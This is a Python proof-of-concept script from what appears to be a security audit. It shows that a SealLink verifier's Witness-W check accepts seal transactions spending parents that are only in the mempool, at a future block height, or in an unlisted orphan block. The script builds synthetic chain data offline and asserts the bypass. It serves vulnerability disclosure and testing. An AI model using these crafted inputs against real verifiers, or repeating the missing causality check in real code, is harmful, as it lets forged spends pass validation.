#!/usr/bin/env python3
"""PoC for F-09 [HIGH, Class I — H2-01 #3]:
_tx_satisfies_witness_w() Ignores Parent Transaction Causality Across All Witness-W Anchors & Seals:
  - SPEC-02 §2.2:68 requires a confirmed transaction's spent prevout to belong to a confirmed
    transaction at height <= h_tx (never mempool, future height, or unlisted/orphan block).
  - tools/seallink_verifier.py:2895-3002 (_tx_satisfies_witness_w) reads chain.get_output(prev_txid, prev_vout)
    or inp["prevout_script_pubkey_hex"] WITHOUT checking whether prev_txid is confirmed at
    height <= h_tx (or even exists in blocks[]).
  - Demonstrated both directly on _tx_satisfies_witness_w AND end-to-end through
    evaluate_single_use_seal() / evaluate_seal() spending:
      (1) an in_mempool parent tx,
      (2) a future-height parent tx (h_parent = 120 > h_spend = 105),
      (3) an orphan/unlisted-block parent tx (block_hash not in blocks[]),
    all of which falsely verify as valid Witness-W confirmed spends!

Runs strictly offline with strict Draft 2020-12 JSON Schema validation enabled.
"""
from __future__ import annotations

import pathlib
import sys
import time

ROOT = pathlib.Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def make_chain_with_parent_case(case: str) -> tuple[sv.Tier1Verifier, sv.ChainView, dict, str, str]:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    assert v.enforce_schemas is True and v.require_jsonschema is True

    sk_iss = sl.deterministic_privkey("f09-iss")
    sk_gra = sl.deterministic_privkey("f09-gra")
    pk_iss = sl.compressed_pubkey(sk_iss)
    pk_gra = sl.compressed_pubkey(sk_gra)
    seal_pol = {"kind": "key", "pk": pk_iss}
    seal_spk = sl.compile_script_policy(seal_pol)[0].hex()
    sig_der = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"

    tip_h = 150
    now = int(time.time())
    bhashes = {h: h32(f"f09-b-{h}") for h in range(95, tip_h + 1)}
    blocks = {bh: h for h, bh in bhashes.items()}
    btimes = {bh: now - (tip_h - h) * 600 - 60 for h, bh in bhashes.items()}

    parent_txid = h32(f"f09-parent-{case}")
    spend_txid = h32(f"f09-spend-{case}")
    seal_txid = h32(f"f09-seal-{case}")
    op_09 = sl.encode_opreturn(0x09, h32("f09-obj")).hex()

    if case == "mempool_parent":
        parent_tx = {
            "in_mempool": True,
            "inputs": [],
            "outputs": {"0": {"script_pubkey_hex": seal_spk}},
        }
    elif case == "future_parent":
        parent_tx = {
            "confirmed_height": 120,
            "block_hash": bhashes[120],  # h=120 > seal_tx h=105!
            "inputs": [],
            "outputs": {"0": {"script_pubkey_hex": seal_spk}},
        }
    elif case == "orphan_parent":
        parent_tx = {
            "confirmed_height": 100,
            "block_hash": h32("f09-orphan-block"),  # NOT in blocks[]!
            "inputs": [],
            "outputs": {"0": {"script_pubkey_hex": seal_spk}},
        }
    elif case == "neg_non_witness_w":
        parent_tx = {
            "confirmed_height": 100,
            "block_hash": bhashes[100],
            "inputs": [],
            "outputs": {"0": {"script_pubkey_hex": seal_spk}},
        }
    else:
        raise ValueError(case)

    # Seal creation tx confirmed at h=105 spending parent_txid:0!
    seal_tx = {
        "confirmed_height": 105,
        "block_hash": bhashes[105],
        "inputs": [
            {
                "prev_txid": parent_txid,
                "prev_vout": 0,
                "script_sig_hex": "00" if case == "neg_non_witness_w" else "",
                "witness": [sig_der, pk_iss],
            },
        ],
        "outputs": {"0": {"script_pubkey_hex": seal_spk}},
    }

    cv_raw = {
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "tip_height": tip_h,
        "tip_hash": bhashes[tip_h],
        "tip_header_time": now - 60,
        "now": now,
        "clock_watermark": now - 10,
        "tip_first_sight": now - 30,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "best_header_height": tip_h,
        "comparison_peers": [{"healthy": True, "height": tip_h, "hash_at_tip": bhashes[tip_h]}],
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bhashes[tip_h]},
            "end": {"height": tip_h, "hash": bhashes[tip_h]},
        },
        "blocks": blocks,
        "block_times": btimes,
        "txs": {parent_txid: parent_tx, seal_txid: seal_tx},
        "utxos": {},
        "spent_by": {},
        "names": {},
    }
    seal_obj = {"txid": seal_txid, "vout": 0, "script_policy": seal_pol}
    return v, sv.ChainView(cv_raw), seal_obj, seal_txid, parent_txid


def main() -> None:
    # --- EXPLOITS (1)-(3): mempool, future-height, and orphan parent all pass Witness-W & evaluate_seal -> 'unspent'! ---
    for case in ("mempool_parent", "future_parent", "orphan_parent"):
        v, ch, seal_obj, seal_txid, _ = make_chain_with_parent_case(case)
        tx = ch.get_tx(seal_txid)
        assert v._tx_satisfies_witness_w(tx, ch) is True, f"Expected Witness-W bypass for {case}"
        state, err, _det = v.evaluate_seal(seal_obj, ch)
        assert state == "unspent" and err is None, (case, state, err)

    # --- NEGATIVE CONTROL: Non-Witness-W input fails _tx_satisfies_witness_w -> ('unavailable', 'CHAIN_TX_CONSTRUCTION') ---
    v_n, ch_n, seal_n, seal_tx_n, _ = make_chain_with_parent_case("neg_non_witness_w")
    assert v_n._tx_satisfies_witness_w(ch_n.get_tx(seal_tx_n), ch_n) is False
    st_n, err_n, _det_n = v_n.evaluate_seal(seal_n, ch_n)
    assert st_n == "unavailable" and err_n == "CHAIN_TX_CONSTRUCTION", (st_n, err_n)

    print(
        "PASS F-09: Confirmed _tx_satisfies_witness_w() & evaluate_seal() accept confirmed Witness-W seal txs spending "
        "in_mempool, future-height (h=120 > h=105), and orphan-block parents + non-Witness-W negative control."
    )


if __name__ == "__main__":
    main()
